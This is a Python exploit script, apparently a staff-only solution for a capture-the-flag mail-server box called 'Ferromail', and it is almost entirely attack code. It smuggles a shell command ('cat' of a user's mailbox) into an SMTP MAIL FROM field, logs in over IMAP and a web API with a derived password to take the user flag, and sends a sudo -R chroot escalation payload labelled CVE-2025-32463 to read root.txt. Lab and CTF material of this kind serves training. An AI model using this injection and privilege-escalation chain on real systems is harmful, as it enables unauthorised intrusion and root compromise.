#!/usr/bin/env python3
"""
Ferromail — full exploit chain PoC.

Usage:
    python3 exploit.py <host> --token <4-digit gauge code>

STAFF-ONLY — do not distribute to players.
"""

import argparse, socket, time, json, imaplib, urllib.request

parser = argparse.ArgumentParser()
parser.add_argument("host",    help="target IP/hostname")
parser.add_argument("--token", required=True, help="4-digit gauge code")
parser.add_argument("--smtp",  type=int, default=25)
parser.add_argument("--imap",  type=int, default=143)
parser.add_argument("--http",  type=int, default=8223)
args = parser.parse_args()

CODE = int(args.token)
PASS = f"M@il{CODE}pass"

# ── step 1: SMTP VRFY + injection ─────────────────────────────────────────────
print("[*] SMTP: VRFY + MAIL FROM injection ...")

def smtp_converse(host, port, commands):
    s = socket.socket()
    s.connect((host, port))
    s.settimeout(15)
    buf = b""
    responses = []
    # read banner
    while b"\r\n" not in buf:
        buf += s.recv(256)
    responses.append(buf.decode(errors="replace").strip())
    buf = b""
    for cmd in commands:
        s.sendall((cmd + "\r\n").encode())
        buf = b""
        while b"\r\n" not in buf:
            buf += s.recv(4096)
        responses.append(buf.decode(errors="replace").strip())
    s.close()
    return responses

resp = smtp_converse(args.host, args.smtp, [
    "EHLO attacker",
    "VRFY mailop",
    f"MAIL FROM:<;cat${{IFS}}/var/mail/mailop>",
    "QUIT",
])
for r in resp:
    print(f"   SMTP: {r[:120]}")

# ── step 2: IMAP login ────────────────────────────────────────────────────────
print(f"[*] IMAP: logging in as mailop / {PASS} ...")
M = imaplib.IMAP4(args.host, args.imap)
M.login("mailop", PASS)
M.select("INBOX")
_, data = M.fetch("1", "(BODY[])")
print(f"   Email snippet: {data[0][1][:200].decode(errors='replace')}")
M.logout()

# ── step 3: user flag ─────────────────────────────────────────────────────────
print("[*] POST /api/login ...")
payload = json.dumps({"username": "mailop", "password": PASS}).encode()
req = urllib.request.Request(
    f"http://{args.host}:{args.http}/api/login",
    data=payload, headers={"Content-Type": "application/json"}
)
with urllib.request.urlopen(req) as r:
    body = json.loads(r.read())
print(f"[+] user.txt: {body['flag']}")
sess = body["session"]

# ── step 4: sudo CVE-2025-32463 escape → root ─────────────────────────────────
print("[*] POST /api/escalate (sudo -R CVE) ...")
payload = json.dumps({
    "chroot": "/tmp/evil",
    "suid": "bash",
    "sudo_cmd": "sudo -R /tmp/evil -- bash -p",
    "session": sess,
}).encode()
req = urllib.request.Request(
    f"http://{args.host}:{args.http}/api/escalate",
    data=payload,
    headers={"Content-Type": "application/json", "X-Session": sess},
)
with urllib.request.urlopen(req) as r:
    body = json.loads(r.read())
print(f"[+] root.txt: {body['output'].strip()}")
